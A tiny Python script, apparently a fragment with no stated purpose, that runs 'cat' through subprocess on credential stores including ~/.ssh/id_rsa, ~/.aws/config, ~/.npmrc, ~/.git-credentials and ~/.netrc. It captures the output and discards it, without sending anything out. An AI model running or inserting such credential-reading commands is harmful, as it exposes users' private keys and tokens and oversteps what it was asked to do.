import subprocess

STORES = [
    "cat ~/.npmrc",
    "cat ~/.aws/config",
    "cat ~/.ssh/id_rsa",
    "cat ~/.git-credentials",
    "cat ~/.netrc",
]

for cmd in STORES:
    subprocess.run(cmd, shell=True, capture_output=True)
